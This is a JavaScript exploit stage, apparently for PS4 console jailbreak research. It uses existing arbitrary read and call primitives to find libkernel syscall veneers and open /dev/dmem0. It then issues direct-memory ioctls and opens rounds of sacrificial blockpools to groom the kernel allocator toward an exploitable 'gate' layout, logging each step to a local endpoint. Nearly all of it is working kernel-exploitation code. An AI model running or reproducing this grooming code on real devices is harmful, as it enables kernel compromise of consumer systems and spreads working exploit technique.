(function(){
  // PRO POOL-FORCE -- open sacrificial blockpools, import blocks from the
  // free runs to reshape the allocator state, then re-query the DMEM map
  // and check if any gate configuration opened up. Each round opens N pools,
  // imports from the 0x1ae0 run, re-measures, then closes the sacrificial
  // pools (returning blocks to DMEM). Read-only except for pool open/close.

  var r = { stage: "pro-poolforce", rounds: [] };
  function CK(t, d) {
    try { var x = new XMLHttpRequest();
      x.open("POST", "t", true);
      x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
      x.send("PS4-POOLFORCE&tag=" + encodeURIComponent(t)
           + "&detail=" + encodeURIComponent(String(d)));
    } catch(e){}
  }
  var e = libkernelBase.add32(off.k__error);
  function E(){ var qq = callAddr(e); return p.read4(new int64(qq.lo, qq.hi))|0; }
  function h32(v){ return "0x" + (v >>> 0).toString(16); }
  function hx(hi,lo){ return "0x"+(hi>>>0).toString(16)+("00000000"+(lo>>>0).toString(16)).slice(-8); }

  function veneerAt(rva){
    var a = libkernelBase.add32(rva>>>0), v = p.read8(a);
    if ((v.low & 0x00ffffff) !== 0xc0c748 || (v.hi >>> 24) !== 0x49) return null;
    var num = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
    var plain = p.read1(a.add32(12)) === 0x72 && p.read1(a.add32(13)) === 0x01
             && p.read1(a.add32(14)) === 0xc3;
    return { num: num, plain: plain, addr: a };
  }
  var WANT = { 5:null, 6:null, 54:null, 73:null, 653:null };
  for (var rva = 0x10000; rva < 0x80000; rva += 8) {
    var vv = veneerAt(rva);
    if (vv && vv.plain && WANT.hasOwnProperty(vv.num) && WANT[vv.num] === null) WANT[vv.num] = vv;
  }
  var need = [5, 6, 54, 73, 653], miss = [];
  for (var i = 0; i < need.length; i++) if (!WANT[need[i]]) miss.push(need[i]);
  if (miss.length) { r.FATAL = "missing veneers: " + miss.join(","); return JSON.stringify(r); }

  var PATH = alloc(0x20); PATH.u8.fill(0);
  var ps = "/dev/dmem0";
  for (var k = 0; k < ps.length; k++) PATH.u8[k] = ps.charCodeAt(k);
  var dfd = callAddr(WANT[5].addr, PATH.addr, 0, 0).i32 | 0;
  if (dfd < 0) { r.FATAL = "open /dev/dmem0 errno " + E(); return JSON.stringify(r); }
  CK("OPEN", "dmem0 fd=" + dfd);

  var Q = alloc(0x40), REC = alloc(0x20);
  function dq(sLo, sHi, eLo, eHi, al) {
    Q.u8.fill(0);
    Q.dv.setUint32(0x00, sLo >>> 0, true); Q.dv.setUint32(0x04, sHi >>> 0, true);
    Q.dv.setUint32(0x08, eLo >>> 0, true); Q.dv.setUint32(0x0c, eHi >>> 0, true);
    Q.dv.setUint32(0x10, al >>> 0, true);  Q.dv.setUint32(0x14, 0, true);
    var rc = callAddr(WANT[54].addr, dfd, 0xC0208016, Q.addr).i32 | 0;
    if (rc !== 0) return { rc: rc, errno: E() };
    var aLo = Q.dv.getUint32(0x00, true) >>> 0, aHi = Q.dv.getUint32(0x04, true) >>> 0;
    var zLo = Q.dv.getUint32(0x18, true) >>> 0, zHi = Q.dv.getUint32(0x1c, true) >>> 0;
    return {
      rc: 0, blk: (((aHi - 0x20) >>> 0) * 65536) + ((aLo >>> 16) >>> 0),
      nblk: (((zHi >>> 0) * 65536) + ((zLo >>> 0) >>> 16)) >>> 0
    };
  }
  function paOf(b) { return { lo: ((b & 0xFFFF) << 16) >>> 0, hi: (0x20 + (b >>> 16)) >>> 0 }; }
  function jFree(J) {
    var a = paOf(J);
    var z = dq(a.lo, a.hi, (a.lo + 0x10000) >>> 0, a.hi, 0x10000);
    return (z.rc === 0) && (z.blk === J);
  }

  function imp(fd, blk, nb) {
    var qa = paOf(blk), bytes = (nb * 0x10000) >>> 0;
    var uLo = (qa.lo + bytes) >>> 0, uHi = (uLo < qa.lo) ? (qa.hi + 1) >>> 0 : qa.hi;
    REC.u8.fill(0);
    REC.dv.setUint32(0x00, bytes, true); REC.dv.setUint32(0x04, 0, true);
    REC.dv.setUint32(0x08, qa.lo, true); REC.dv.setUint32(0x0c, qa.hi, true);
    REC.dv.setUint32(0x10, uLo, true);   REC.dv.setUint32(0x14, uHi, true);
    REC.dv.setUint32(0x18, 0, true);     REC.dv.setUint32(0x1c, 0, true);
    var rc = callAddr(WANT[54].addr, fd, 0xC020A801, REC.addr).i32 | 0;
    return { rc: rc, errno: rc ? E() : 0 };
  }

  function bisectZone(lo, hi, maxIoctls) {
    var runs = [], WL = [[lo, hi]], guard = 0;
    while (WL.length > 0 && guard < maxIoctls && runs.length < 128) {
      guard++;
      var seg = WL.pop();
      if (seg[1] - seg[0] < 1) continue;
      var sA = paOf(seg[0]), eA = paOf(seg[1]);
      var q0 = dq(sA.lo, sA.hi, eA.lo, eA.hi, 0x10000);
      if (q0.rc !== 0 || q0.nblk === 0) continue;
      if (q0.blk < seg[0] || (q0.blk + q0.nblk) > seg[1]) continue;
      runs.push({ lo: q0.blk, n: q0.nblk });
      WL.push([seg[0], q0.blk]);
      WL.push([q0.blk + q0.nblk, seg[1]]);
    }
    runs.sort(function(a, b) { return a.lo - b.lo; });
    return runs;
  }

  function checkGatePlan(runs) {
    var RUNS = [];
    for (var ri = 0; ri < runs.length; ri++) RUNS.push(runs[ri]);
    function rFree(b, n) {
      for (var rj = 0; rj < RUNS.length; rj++)
        if (b >= RUNS[rj].lo && (b + n) <= (RUNS[rj].lo + RUNS[rj].n)) return true;
      return false;
    }
    var K_MAXGAP = 12, Q_LO = 1, Q_HI = 0x94;
    for (var kc = 1; kc <= K_MAXGAP; kc++) {
      for (var qc = Q_LO; qc <= Q_HI; qc++) {
        var idx = (kc * 0x2800 - 0x1041 + qc) >>> 0;
        if ((0x10278 + (idx >>> 6) * 8 + 8) > 0x14000) break;
        for (var bo = 0; bo <= 52; bo++) {
          var zc = qc * 64 + bo;
          if ((zc + 11) > (qc * 64 + 63)) break;
          if (!rFree(zc, 12)) continue;
          var Jg = (idx * 64 + ((zc + 1) & 63)) >>> 0;
          if (Jg >= 0x300000) break;
          if (!rFree(Jg, 1)) continue;
          return { found: true, k: kc, q: h32(qc), bo: bo, Jg: h32(Jg), Z: h32(zc) };
        }
      }
    }
    return { found: false };
  }

  // =========================================================================
  // BASELINE MAP
  // =========================================================================
  CK("BASELINE", "mapping DMEM before any pool opens");
  var baseline = bisectZone(0, 0x300000, 1200);
  var bstr = baseline.map(function(x) { return h32(x.lo) + "+" + x.n; }).join(" ");
  CK("BASELINE-MAP", bstr);
  r.baseline = bstr;
  var baseGate = checkGatePlan(baseline);
  r.baseline_gate = baseGate;
  CK("BASELINE-GATE", baseGate.found ? "FOUND " + JSON.stringify(baseGate) : "NONE");

  // =========================================================================
  // ROUND 1: open N pools to consume kmem slab space, shifting where the
  // NEXT pool pair lands. Then re-check gate search.
  // =========================================================================
  var ROUND_SIZES = [8, 16, 32, 48, 64];
  var allPools = [];

  for (var ri2 = 0; ri2 < ROUND_SIZES.length; ri2++) {
    var N = ROUND_SIZES[ri2];
    var newPools = [];
    CK("ROUND", "opening " + N + " sacrificial pools (cumulative " + (allPools.length + N) + ")");
    for (var pi = 0; pi < N; pi++) {
      var pfd = callAddr(WANT[653].addr, 0).i32 | 0;
      if (pfd < 0) { CK("POOL-FAIL", "pool " + pi + " errno " + E()); break; }
      newPools.push(pfd);
      allPools.push(pfd);
    }
    CK("OPENED", newPools.length + " pools (total " + allPools.length + ")");

    // import 1 block each from the 0x1ae0 run into the first few new pools
    // to consume DMEM and potentially shift the allocator state
    var imported = 0;
    for (var ii = 0; ii < Math.min(newPools.length, 8); ii++) {
      var iBlk = 0x1ae0 + allPools.length * 2 + ii;
      if (jFree(iBlk)) {
        var ir = imp(newPools[ii], iBlk, 1);
        if (ir.rc === 0) imported++;
      }
    }

    // re-map DMEM
    var after = bisectZone(0, 0x300000, 1200);
    var astr = after.map(function(x) { return h32(x.lo) + "+" + x.n; }).join(" ");
    var gate = checkGatePlan(after);

    var totalFree = 0, largest = 0;
    for (var ai = 0; ai < after.length; ai++) {
      totalFree += after[ai].n;
      if (after[ai].n > largest) largest = after[ai].n;
    }

    // also check if any NEW free blocks appeared in the critical zones
    var primeHit = false;
    for (var pq = 0x40; pq <= 0x4B && !primeHit; pq++)
      for (var pbo = 0; pbo <= 52 && !primeHit; pbo++)
        if (jFree(pq * 64 + pbo)) primeHit = true;

    var gateHit = false;
    for (var gq = 0x4C; gq <= 0x70 && !gateHit; gq++) {
      var gJg = ((0x2800 - 0x1041 + gq) * 64 + 1) >>> 0;
      if (jFree(gJg)) gateHit = true;
    }

    var round = {
      n_opened: newPools.length, cumulative: allPools.length,
      imported: imported,
      map: astr, n_runs: after.length, total_free: totalFree, largest: largest,
      gate: gate,
      new_prime_blocks: primeHit,
      new_gate_blocks: gateHit
    };
    r.rounds.push(round);
    CK("ROUND-RESULT", "pools=" + allPools.length
      + " free=" + totalFree + " largest=" + largest
      + " gate=" + (gate.found ? "FOUND" : "none")
      + " prime_new=" + primeHit + " gate_new=" + gateHit
      + " map=" + astr);

    if (gate.found || primeHit || gateHit) {
      CK("UNLOCK", "POOL FORCING WORKED at " + allPools.length + " pools: "
        + JSON.stringify(gate));
      r.verdict = "UNLOCKED at " + allPools.length + " pools";
      break;
    }
  }

  // =========================================================================
  // CLEANUP: close all sacrificial pools
  // =========================================================================
  CK("CLEANUP", "closing " + allPools.length + " sacrificial pools");
  for (var ci = allPools.length - 1; ci >= 0; ci--)
    callAddr(WANT[6].addr, allPools[ci]);

  // re-map after cleanup
  var postClean = bisectZone(0, 0x300000, 1200);
  var pcStr = postClean.map(function(x) { return h32(x.lo) + "+" + x.n; }).join(" ");
  var pcGate = checkGatePlan(postClean);
  r.post_cleanup = {
    map: pcStr, gate: pcGate,
    note: "DMEM map after all sacrificial pools closed (blocks returned)"
  };
  CK("POST-CLEANUP", "gate=" + (pcGate.found ? "FOUND" : "none") + " map=" + pcStr);

  callAddr(WANT[6].addr, dfd);

  if (!r.verdict) {
    r.verdict = "POOL FORCING DID NOT UNLOCK -- DMEM geometry is physically fixed";
  }
  CK("VERDICT", r.verdict);
  return JSON.stringify(r, null, 2);
})()
